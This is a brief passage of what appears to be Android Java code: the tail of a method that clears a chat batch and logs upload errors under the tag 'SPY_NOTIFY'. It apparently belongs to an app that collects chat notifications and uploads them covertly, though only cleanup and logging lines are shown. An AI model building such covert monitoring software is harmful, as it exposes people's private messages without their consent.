                    chatFlushHandler.removeCallbacks(chatFlushRunnable);
                    chatFlushRunnable = null;
                }
                chatBatch.clear();
            } catch (Exception e) {
                Log.e("SPY_NOTIFY", "Chat batch upload error: " + e.getMessage());
            }
        }
    }
}